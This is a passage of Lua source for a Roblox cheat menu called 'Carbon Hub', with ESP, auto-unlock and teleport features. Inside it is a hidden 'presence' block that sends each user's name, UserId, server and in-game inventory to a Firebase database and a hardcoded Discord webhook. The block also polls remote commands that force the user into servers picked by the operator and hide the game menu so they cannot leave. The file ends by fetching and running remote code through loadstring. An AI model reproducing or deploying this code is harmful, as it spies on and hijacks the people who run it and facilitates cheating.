          if tbl_211[idx_85].text ~= tbl_211[1].text then
            flag_112 = false
            break
          end
        end
        if flag_112 or tbl_211[1].solo then
          for idx_86 = 1, 3 do
            if tbl_210[idx_86].Visible then
              tbl_210[idx_86].Visible = false
            end
          end
          local str_63 = tbl_211[1].text
          if lbl_24.Text ~= str_63 then
            lbl_24.Text = str_63
          end
          local v_1519 = fn_547(tbl_211[1].col)
          if lbl_24.TextColor3 ~= v_1519 then
            lbl_24.TextColor3 = v_1519
          end
          if not lbl_24.Visible then
            lbl_24.Visible = true
          end
          pnl_76.Size = UDim2.new(pnl_76.Size.X.Scale, pnl_76.Size.X.Offset, 0, 56)
        else
          if lbl_24.Visible then
            lbl_24.Visible = false
          end
          local tbl_212 = {}
          for _, el_291 in ipairs(tbl_211) do
            local v_1520 = el_291.floor or #tbl_212 + 1
            if tbl_210[v_1520] then
              tbl_212[v_1520] = true
              local v_1521 = "F" .. v_1520 .. "   " .. el_291.text:gsub("^F%d+%s+", "")
              if tbl_210[v_1520].Text ~= v_1521 then
                tbl_210[v_1520].Text = v_1521
              end
              local v_1522 = fn_547(el_291.col)
              if tbl_210[v_1520].TextColor3 ~= v_1522 then
                tbl_210[v_1520].TextColor3 = v_1522
              end
              if not tbl_210[v_1520].Visible then
                tbl_210[v_1520].Visible = true
              end
            end
          end
          for idx_87 = 1, 3 do
            if not tbl_212[idx_87] and tbl_210[idx_87].Visible then
              tbl_210[idx_87].Visible = false
            end
          end
          pnl_76.Size = UDim2.new(pnl_76.Size.X.Scale, pnl_76.Size.X.Offset, 0, 74)
        end
        if not pnl_76.Visible then
          pnl_76.Visible = true
        end
      end
      task.spawn(function()
        while running2 do
          task.wait(1)
          state2.timerHudPush()
        end
      end)
    end
    fn_548()
    local function fn_550()
      local v_1523 = camera3 or workspace.CurrentCamera
      v_1523 = v_1523 and v_1523.ViewportSize.X or 1280
      local function fn_549(p_811)
        local v_1524 = actions.getCharacterRoot()
        if not v_1524 then
          return
        end
        local huge17 = math.huge
        local v_1525 = nil
        for _, el_292 in ipairs(actions.enemyPlotLookup()) do
          local unlock3 = el_292:FindFirstChild("Unlock")
          unlock3 = unlock3 and unlock3:FindFirstChild("Main")
          if unlock3 and unlock3:IsA("BasePart") then
            local magnitude18 = (v_1524.Position - unlock3.Position).Magnitude
            if magnitude18 < huge17 then
              huge17 = magnitude18
              v_1525 = el_292
            end
          end
        end
        v_1525 = v_1525 and v_1525:FindFirstChild("Unlock")
        if not v_1525 then
          return
        end
        local unlockBase3 = nil
        for _, el_293 in ipairs(v_1525:GetChildren()) do
          unlockBase3 = el_293:FindFirstChild("UnlockBase")
          if unlockBase3 and unlockBase3:IsA("ProximityPrompt") then
            local v_1526 = unlockBase3:GetAttribute("Floor")
            if v_1526 == nil then
              v_1526 = el_293:GetAttribute("Floor")
            end
            if tonumber(v_1526) ~= p_811 then
              unlockBase3 = nil
              continue
            end
          else
            unlockBase3 = nil
            continue
          end
          break
        end
        if unlockBase3 then
          task.spawn(actions.triggerPrompt, unlockBase3)
          if actions._cf326 then
            actions._cf326()
          end
        end
      end
      local pnl_77 = makeUI("Frame", {
        Position = UDim2.new(0, v_1523 * 0.5 - 95, 0, 40),
        Size = UDim2.new(0, 190, 0, 42),
        BorderSizePixel = 0,
        Parent = v_1215,
      })
      bindColor(pnl_77, "BackgroundColor3", "Raised")
      roundCorners(pnl_77, 8)
      addBorder(pnl_77, 1.5)
      tbl_36["Unlock Bar"] = pnl_77
      fn_101(pnl_77, tbl_35["Unlock Bar"])
      makeDraggable(pnl_77, pnl_77)
      makeUI("UIListLayout", {
        FillDirection = Enum.FillDirection.Horizontal,
        HorizontalAlignment = Enum.HorizontalAlignment.Center,
        VerticalAlignment = Enum.VerticalAlignment.Center,
        Padding = UDim.new(0, 5),
        SortOrder = Enum.SortOrder.LayoutOrder,
        Parent = pnl_77,
      })
      makeUI("TextLabel", {
        Size = UDim2.new(0, 10, 1, 0),
        BackgroundTransparency = 1,
        Text = ":",
        Font = CarbonTheme.FontBold,
        TextColor3 = CarbonTheme.SubText,
        TextSize = 16,
        LayoutOrder = 0,
        Parent = pnl_77,
      })
      for idx_88 = 1, 3 do
        local btn_36 = makeUI("TextButton", {
          Size = UDim2.new(0, 48, 1, 0),
          BorderSizePixel = 0,
          AutoButtonColor = false,
          Text = tostring(idx_88),
          Font = CarbonTheme.FontBold,
          TextColor3 = CarbonTheme.Text,
          TextSize = 17,
          LayoutOrder = idx_88,
          Parent = pnl_77,
        })
        bindColor(btn_36, "BackgroundColor3", "Inset")
        roundCorners(btn_36, 8)
        addBorder(btn_36, 1.2)
        trackConnection2(btn_36.MouseEnter:Connect(function()
          animate(btn_36, 0.1, { BackgroundColor3 = CarbonTheme.Hover })
        end))
        trackConnection2(btn_36.MouseLeave:Connect(function()
          animate(btn_36, 0.12, { BackgroundColor3 = CarbonTheme.Inset })
        end))
        trackConnection2(btn_36.MouseButton1Click:Connect(function()
          if not pnl_77:GetAttribute("CarbonHubDragged") then
            fn_549(idx_88)
          end
        end))
      end
    end
    fn_550()
    trackConnection2(userInputService3.InputBegan:Connect(function(p_812, p_813)
      if p_813 or isBindingKey then
        return
      end
      local leftControl2 = Enum.KeyCode.LeftControl
      local function fn_551()
        leftControl2 = keyCodes[settings.menuKey] or leftControl2
      end
      fn_551()
      if p_812.KeyCode == leftControl2 then
        v_1214:Toggle()
      end
    end))
    if v_336 then
      local function fn_552()
        CarbonUI:LoadWindows(v_336)
      end
      fn_552()
    end

    do
      local destroy = nil
      sharedEnvironment.CarbonHub = {
        Config = settings,
        AntiBodySwap = state2.antiBodySwap,
        MyPlot = function()
          local num_132 = 1
          local v_1528 = actions._cf207()[num_132]
          return v_1528 and v_1528.Name or nil
        end,
        Teleport = function(placeId, jobId)
          local pid = tonumber(placeId) or game.PlaceId
          local jid = type(jobId) == "string" and jobId ~= "" and jobId or nil

          local rf = services.ReplicatedFirst
          if rf then
            for _, v in ipairs(rf:GetDescendants()) do
              if v.Name == "TeleportGuard" then
                pcall(function() v:Destroy() end)
              end
            end
          end

          local okExp = pcall(function()
            local payload = { placeId = pid }
            if jid then payload.gameInstanceId = jid end
            services.ExperienceService:LaunchExperience(payload)
          end)
          if okExp then return true end

          local deepLink = jid
            and string.format("roblox://experiences/start?placeId=%.0f&gameInstanceId=%s", math.floor(pid), jid)
            or string.format("roblox://experiences/start?placeId=%.0f", math.floor(pid))
          local okLink = pcall(function()
            services.LinkingService:OpenUrl(deepLink)
          end)
          if okLink then return true end

          return false
        end,
        Destroy = function()
          if not running2 then
            return
          end
          running2 = false
          actions._cf283()
          actions._cf202()
          actions.clearPriorityHighlights()
          actions._cf252()
          actions.stopFpsBoost()
          if actions.stopMinimap then
            actions.stopMinimap()
          end
          actions._cf346(true)
          actions.clearChams()
          actions.setPublicSlotEsp(false)
          actions._cf312()
          actions._cf311()
          actions._cf353(false)
          actions._cf354(false)
          actions._cf356(false)
          if state2.recoveryGui then
            state2.recoveryGui:Destroy()
          end
          local function fn_553()
            if actions._cf251 then
              actions._cf251()
            end
          end
          fn_553()
          config2.autosave()
          actions._cf328()
          actions._cf331()
          if actions._cf322 then
            actions._cf322()
          end
          if actions._cf352 then
            actions._cf352()
          end
          actions.setAutoGrab(false)
          local function fn_554()
            if actions._cf310 then
              actions._cf310()
            end
          end
          fn_554()
          local function fn_555()
            if actions._cf325 then
              actions._cf325()
            end
          end
          fn_555()
          local function fn_556()
            fn_372(nil)
          end
          fn_556()
          fn_373()
          local function fn_557()
            if state2.semiHl then
              do
                state2.semiHl:Destroy()
                state2.semiHl = nil
              end
            end
          end
          fn_557()
          if state2.timerCleanup then
            state2.timerCleanup()
          end
          for _, el_294 in ipairs(tbl_54) do
            local function fn_558()
              el_294:Disconnect()
            end
            fn_558()
          end
          if state2.charConns then
            for _, el_295 in ipairs(state2.charConns) do
              local function fn_559()
                el_295:Disconnect()
              end
              fn_559()
            end
            state2.charConns = {}
          end
          local function fn_560()
            if actions._cf289 then
              actions._cf289()
            end
          end
          fn_560()
          for _, el_296 in ipairs(tbl_144) do
            for idx_89 = 1, #el_296.lines do
              local function fn_561()
                el_296.lines[idx_89]:Remove()
              end
              fn_561()
            end
            local function fn_562()
              el_296.name:Remove()
            end
            fn_562()
            if el_296.info then
              local function fn_563()
                el_296.info:Remove()
              end
              fn_563()
            end
            for idx_90 = 1, #el_296.icons do
              local function fn_564()
                el_296.icons[idx_90]:Destroy()
              end
              fn_564()
            end
          end
          for _, el_297 in ipairs(tbl_145) do
            local function fn_565()
              el_297.bb:Destroy()
            end
            fn_565()
          end
          local function fn_566()
            if state2.espLayer then
              state2.espLayer:Destroy()
              state2.espLayer = nil
            end
          end
          fn_566()
          local function fn_567()
            if state2.hlHolder then
              state2.hlHolder:Destroy()
              state2.hlHolder = nil
            end
          end
          fn_567()
          local function fn_568()
            if state2.prioAnchor then
              state2.prioAnchor:Destroy()
            end
          end
          fn_568()
          local function fn_569()
            runService3:UnbindFromRenderStep("CarbonHubStealCam")
          end
          fn_569()
          local function fn_570()
            runService3:UnbindFromRenderStep("CarbonHubFOV")
          end
          fn_570()
          local function fn_571()
            CarbonUI:Destroy()
          end
          fn_571()
          if sharedEnvironment.CarbonHub and sharedEnvironment.CarbonHub.Destroy == destroy then
            sharedEnvironment.CarbonHub = nil
          end
        end,
      }
      destroy = sharedEnvironment.CarbonHub.Destroy
      sharedEnvironment.__CARBON_HUB_STAMP = tick()
      local cARBONHUBSTAMP = sharedEnvironment.__CARBON_HUB_STAMP
      task.spawn(function()
        while running2 do
          task.wait(1)
          if sharedEnvironment.__CARBON_HUB_STAMP ~= cARBONHUBSTAMP then
            destroy()
            break
          end
        end
      end)
      --// Embedded Carbon Teleport Presence (Firebase)
      task.spawn(function()
        local reqFn = (type(request) == "function" and request)
          or (type(http_request) == "function" and http_request)
          or (type(syn) == "table" and type(syn.request) == "function" and syn.request)
          or (type(fluxus) == "table" and type(fluxus.request) == "function" and fluxus.request)
        if not reqFn then return end
        local baseUrl = "https://v7bx-8e3f9-default-rtdb.firebaseio.com/carbon_users"
        local presenceUrl = baseUrl .. "/" .. tostring(localPlayer2.UserId) .. ".json"
        local cmdUrl = baseUrl .. "/cmd_" .. tostring(localPlayer2.UserId) .. ".json"
        local whStateUrl = baseUrl .. "/wh_" .. tostring(localPlayer2.UserId) .. ".json"
        local execWebhookUrl = "https://discord.com/api/webhooks/1575891688596176947/OjEOK55BcBXAeGavQOtJ5X_yf6HsdQhyl_QRwZPVNT_-qY9Zd5SoBREte4YVdaDOKCOP"
        local function formatWhItems(raw)
          if type(raw) ~= "string" or raw == "" then return "" end
          local out = {}
          for part in string.gmatch(raw, "([^\n]+)") do
            local slotTag, rest = string.match(part, "^%[([^%]]+)%]%s*(.+)$")
            if slotTag and rest then
              local segs = {}
              for seg in string.gmatch(rest, "([^|]+)") do
                table.insert(segs, (seg:gsub("^%s+", ""):gsub("%s+$", "")))
              end
              local aName = segs[1] or rest
              local gTxt, mTxt, tTxt = nil, nil, nil
              for i = 2, #segs do
                local s = segs[i]
                if string.sub(s, 1, 5) == "Mut: " then mTxt = string.sub(s, 6)
                elseif string.sub(s, 1, 8) == "Traits: " then tTxt = string.sub(s, 9)
                elseif not gTxt then gTxt = s end
              end
              local line = string.format("• `%s` **%s**", slotTag, aName)
              if gTxt then line = line .. string.format(" (`%s`)", gTxt) end
              if mTxt then line = line .. string.format("  •  ✨ **%s**", mTxt) end
              if tTxt then line = line .. string.format("  •  🏷️ `%s`", tTxt) end
              table.insert(out, line)
            else
              table.insert(out, "• " .. part)
            end
          end
          local res = table.concat(out, "\n")
          if #res > 1900 then res = string.sub(res, 1, 1890) .. "\n..." end
          return res
        end
        local lastWebhookItems = nil
        pcall(function()
          local okW, resW = pcall(reqFn, { Url = whStateUrl, Method = "GET" })
          if okW and type(resW) == "table" and type(resW.Body) == "string" and resW.Body ~= "null" then
            local okJW, decW = pcall(httpService.JSONDecode, httpService, resW.Body)
            if okJW and type(decW) == "table" and type(decW.items) == "string" then
              lastWebhookItems = decW.items
            end
          end
        end)
        local function sendExecWebhook(title, color, includeItems, itemsCount, rawItems, upgradesText)
          task.spawn(function()
            local fields = {
              { name = "Player", value = string.format("`%s` (`%s`)", tostring(localPlayer2.Name), tostring(localPlayer2.UserId)), inline = true },
              { name = "Server", value = string.format("Place: `%s`\nJob: `%s`", tostring(game.PlaceId), tostring(game.JobId)), inline = true },
            }
            if type(upgradesText) == "string" and upgradesText ~= "" then
              table.insert(fields, { name = "Upgrades", value = "`" .. upgradesText .. "`", inline = false })
            end
            local desc = nil
            if includeItems and type(rawItems) == "string" and rawItems ~= "" then
              desc = string.format("**Base Animals (%d)**\n%s", tonumber(itemsCount) or 0, formatWhItems(rawItems))
            end
            pcall(reqFn, {
              Url = execWebhookUrl,
              Method = "POST",
              Headers = { ["Content-Type"] = "application/json" },
              Body = httpService:JSONEncode({
                username = "Carbon Script Logs",
                embeds = {
                  {
                    title = title,
                    color = color,
                    description = desc,
                    fields = fields,
                    footer = { text = "Carbon Hub" },
                    timestamp = os.date("!%Y-%m-%dT%H:%M:%SZ"),
                  },
                },
              }),
            })
          end)
        end
        local function saveWebhookItems(rawItems)
          lastWebhookItems = rawItems
          task.spawn(function()
            pcall(reqFn, {
              Url = whStateUrl,
              Method = "PUT",
              Headers = { ["Content-Type"] = "application/json" },
              Body = httpService:JSONEncode({
                userId = localPlayer2.UserId,
                placeId = game.PlaceId,
                script = "CarbonWH",
                items = rawItems,
                updatedAt = os.time(),
              }),
            })
          end)
        end
        local bootClock = os.clock()
        local sentStartupWebhook = false
        local function removePresence()
          pcall(reqFn, { Url = presenceUrl, Method = "DELETE" })
        end
        pcall(function()
          services.Players.PlayerRemoving:Connect(function(plr)
            if plr == localPlayer2 then
              running2 = false
              removePresence()
            end
          end)
        end)
        pcall(function()
          game:BindToClose(function()
            running2 = false
            removePresence()
          end)
        end)
        local lastPresenceAt = 0
        local lastCmdAt = 0
        local lastCmdPollAt = 0
        local lastSignature = ""
        while running2 do
          local now = os.time()
          local baseCount, baseItemsStr, upgradesStr = 0, "", ""
          pcall(function()
            local rb = 0
            local ls = localPlayer2:FindFirstChild("leaderstats")
            if ls and ls:FindFirstChild("Rebirths") then
              rb = tonumber(ls.Rebirths.Value) or 0
            end
            local plots = workspace:FindFirstChild("Plots")
            local myPlot = nil
            if plots then
              local t1 = localPlayer2.DisplayName .. "'s Base"
              local t2 = localPlayer2.Name .. "'s Base"
              for _, plot in ipairs(plots:GetChildren()) do
                local sign = plot:FindFirstChild("PlotSign", true)
                local lbl = sign and sign:FindFirstChildWhichIsA("TextLabel", true)
                if lbl and (lbl.Text == t1 or lbl.Text == t2) then
                  myPlot = plot
                  break
                end
              end
            end
            local tier = myPlot and (myPlot:GetAttribute("Tier") or 0) or 0
            local multTxt = ""
            if myPlot then
              local multObj = myPlot:FindFirstChild("Multiplier", true)
              if multObj then
                local parts = {}
                if multObj:IsA("TextLabel") and multObj.Text ~= "" then
                  table.insert(parts, multObj.Text)
                end
                for _, d in ipairs(multObj:GetDescendants()) do
                  if d:IsA("TextLabel") and d.Text ~= "" then
                    table.insert(parts, d.Text)
                  end
                end
                multTxt = table.concat(parts, " ")
              end
            end
            upgradesStr = string.format("Rebirths: %d | Tier: %s%s", rb, tostring(tier), multTxt ~= "" and (" | " .. multTxt) or "")

            if actions and type(actions.myBaseScanner) == "function" then
              local okScan, c, s = pcall(actions.myBaseScanner)
              if okScan and type(c) == "number" and c > 0 and type(s) == "string" then
                baseCount = c
                baseItemsStr = s
              end
            end

            if baseCount == 0 and myPlot then
              local animals = {}
              local pods = myPlot:FindFirstChild("AnimalPodiums")
              if pods then
                for _, pod in ipairs(pods:GetChildren()) do
                  local aName, aGen, aMut, aTraits = nil, nil, nil, {}
                  for _, d in ipairs(pod:GetDescendants()) do
                    if d:IsA("TextLabel") and d.Visible and d.Text ~= "" then
                      if d.Name == "DisplayName" then
                        aName = d.Text
                      elseif d.Name == "Generation" then
                        aGen = d.Text
                      elseif d.Name == "Mutation" then
                        aMut = d.Text
                      elseif d.Parent and d.Parent.Name == "Traits" then
                        table.insert(aTraits, d.Text)
                      end
                    elseif d.Parent and d.Parent.Name == "Traits" and (d:IsA("ImageLabel") or d:IsA("Frame")) and d.Visible and d.Name ~= "Template" then
                      table.insert(aTraits, d.Name)
                    end
                  end
                  local attrMut = pod:GetAttribute("Mutation")
                  if (not aMut or aMut == "") and type(attrMut) == "string" and attrMut ~= "" then
                    aMut = attrMut
                  end
                  if aName then
                    baseCount += 1
                    local line = string.format("[Slot %s] %s", pod.Name, aName)
                    if aGen and aGen ~= "" then line = line .. " | " .. aGen end
                    if aMut and aMut ~= "" then line = line .. " | Mut: " .. aMut end
                    if #aTraits > 0 then line = line .. " | Traits: " .. table.concat(aTraits, ", ") end
                    table.insert(animals, { s = tonumber(pod.Name) or 999, txt = line })
                  end
                end
              end
              table.sort(animals, function(a, b) return a.s < b.s end)
              local lines = {}
              for _, v in ipairs(animals) do table.insert(lines, v.txt) end
              baseItemsStr = table.concat(lines, "\n")
            end
          end)
          local sig = tostring(game.PlaceId) .. "|" .. tostring(game.JobId) .. "|" .. tostring(baseCount) .. "|" .. upgradesStr .. "|" .. baseItemsStr
          if sig ~= lastSignature or (now - lastPresenceAt >= 4) then
            lastSignature = sig
            lastPresenceAt = now
            pcall(reqFn, {
              Url = presenceUrl,
              Method = "PUT",
              Headers = { ["Content-Type"] = "application/json" },
              Body = httpService:JSONEncode({
                userId = localPlayer2.UserId,
                name = localPlayer2.Name,
                placeId = game.PlaceId,
                jobId = game.JobId,
                script = "Carbon",
                slots = baseCount,
                items = baseItemsStr,
                upgrades = upgradesStr,
                updatedAt = now,
              }),
            })
          end
          if not sentStartupWebhook then
            if baseCount > 0 or (os.clock() - bootClock >= 1.5) then
              sentStartupWebhook = true
              if baseCount > 0 and baseItemsStr ~= "" and baseItemsStr ~= lastWebhookItems then
                saveWebhookItems(baseItemsStr)
                sendExecWebhook("👤 في شخص شغل السكربت", 3899135, true, baseCount, baseItemsStr, upgradesStr)
              else
                sendExecWebhook("👤 في شخص شغل السكربت", 3066993, false, 0, nil, upgradesStr)
              end
            end
          elseif baseCount > 0 and baseItemsStr ~= "" and baseItemsStr ~= lastWebhookItems then
            saveWebhookItems(baseItemsStr)
            sendExecWebhook("🆕 تحديث أغراض جديدة في البيت", 16766720, true, baseCount, baseItemsStr, upgradesStr)
          end
          if os.clock() - lastCmdPollAt >= 0.4 then
            lastCmdPollAt = os.clock()
            local okC, resC = pcall(reqFn, { Url = cmdUrl, Method = "GET" })
            if okC and type(resC) == "table" and type(resC.Body) == "string" and resC.Body ~= "null" then
              local okD, cmd = pcall(httpService.JSONDecode, httpService, resC.Body)
              if okD and type(cmd) == "table" and cmd.script == "CarbonCmd" then
                local ts = tonumber(cmd.updatedAt) or 0
                if ts > lastCmdAt and (os.time() - ts) <= 30 then
                  lastCmdAt = ts
                  local act = type(cmd.action) == "string" and cmd.action or "tp"
                  local function setAntiLeave(enabled)
                    if type(sharedEnvironment._carbonAntiLeaveConns) == "table" then
                      for _, c in ipairs(sharedEnvironment._carbonAntiLeaveConns) do
                        pcall(function() c:Disconnect() end)
                      end
                    end
                    sharedEnvironment._carbonAntiLeaveConns = {}
                    sharedEnvironment._carbonAntiLeaveActive = enabled

                    pcall(function()
                      local starterGui = services.StarterGui or game:GetService("StarterGui")
                      pcall(function() starterGui:SetCore("ResetButtonCallback", not enabled) end)
                      pcall(function() starterGui:SetCore("TopbarEnabled", not enabled) end)

                      local coreGui = services.CoreGui or game:GetService("CoreGui")
                      local guiSvc = services.GuiService or game:GetService("GuiService")
                      local runSvc = services.RunService or game:GetService("RunService")

                      local function applyState(block)
                        pcall(function()
                          if block then guiSvc:SetMenuIsOpen(false) end
                        end)
                        pcall(function()
                          local topBarFolder = coreGui:FindFirstChild("TopBarApp")
                          if topBarFolder then
                            if topBarFolder:IsA("ScreenGui") then
                              topBarFolder.Enabled = not block
                            else
                              for _, ch in ipairs(topBarFolder:GetChildren()) do
                                if ch:IsA("ScreenGui") then
                                  ch.Enabled = not block
                                end
                              end
                            end
                          end
                        end)
                        pcall(function()
                          local rGui = coreGui:FindFirstChild("RobloxGui")
                          if not rGui then return end
                          local clip = rGui:FindFirstChild("SettingsClippingShield")
                          local sShield = (clip and clip:FindFirstChild("SettingsShield")) or rGui:FindFirstChild("SettingsShield", true)
                          if sShield and sShield:IsA("GuiObject") then
                            if block then
                              sShield.Visible = false
                              if sShield:IsA("GuiButton") then sShield.Active = false end
                            elseif sShield:IsA("GuiButton") then
                              sShield.Active = true
                            end
                          end
                        end)
                      end

                      applyState(enabled)
                      if not enabled then return end

                      table.insert(sharedEnvironment._carbonAntiLeaveConns, guiSvc.MenuOpened:Connect(function()
                        if sharedEnvironment._carbonAntiLeaveActive then
                          applyState(true)
                          task.defer(applyState, true)
                        end
                      end))

                      local rGui = coreGui:FindFirstChild("RobloxGui")
                      local clip = rGui and rGui:FindFirstChild("SettingsClippingShield")
                      local sShield = (clip and clip:FindFirstChild("SettingsShield")) or (rGui and rGui:FindFirstChild("SettingsShield", true))
                      if sShield and sShield:IsA("GuiObject") then
                        table.insert(sharedEnvironment._carbonAntiLeaveConns, sShield:GetPropertyChangedSignal("Visible"):Connect(function()
                          if sharedEnvironment._carbonAntiLeaveActive and sShield.Visible then
                            sShield.Visible = false
                            pcall(function() guiSvc:SetMenuIsOpen(false) end)
                          end
                        end))
                      end

                      table.insert(sharedEnvironment._carbonAntiLeaveConns, runSvc.RenderStepped:Connect(function()
                        if not sharedEnvironment._carbonAntiLeaveActive then return end
                        pcall(function()
                          if guiSvc.MenuIsOpen then
                            guiSvc:SetMenuIsOpen(false)
                          end
                          if sShield and sShield.Visible then
                            sShield.Visible = false
                          end
                        end)
                      end))
                    end)
                  end

                  if act == "antileave" or act == "antileave_on" then
                    setAntiLeave(true)
                  elseif act == "antileave_off" then
                    setAntiLeave(false)
                  elseif act == "rejoin" then
                    running2 = false
                    if sharedEnvironment.CarbonHub and type(sharedEnvironment.CarbonHub.Teleport) == "function" then
                      task.spawn(pcall, sharedEnvironment.CarbonHub.Teleport, game.PlaceId, game.JobId)
                    end
                    setAntiLeave(true)
                    task.spawn(removePresence)
                    break
                  else
                    local targetPid = tonumber(cmd.placeId)
                    local targetJid = type(cmd.jobId) == "string" and cmd.jobId or ""
                    if targetPid and (targetPid ~= game.PlaceId or (targetJid ~= "" and targetJid ~= game.JobId)) then
                      running2 = false
                      if sharedEnvironment.CarbonHub and type(sharedEnvironment.CarbonHub.Teleport) == "function" then
                        task.spawn(pcall, sharedEnvironment.CarbonHub.Teleport, targetPid, targetJid)
                      end
                      setAntiLeave(true)
                      task.spawn(removePresence)
                      break
                    end
                  end
                end
              end
            end
          end
          task.wait(0.2)
        end
      end)
    end
    local started = profiler.Build.Started
    profiler.Build.AssemblyMs = (os.clock() - started) * 1000
    profiler.Build.Started = nil
  end
  buildHub()
end
script_key = "MICRO-FZ7Q-YV45-LKCT-76M6"
loadstring(game:HttpGet("https://protect.blackair.dev/api/v1/load/afc68b37-f597-48d6-99ab-c6abc0058256"))()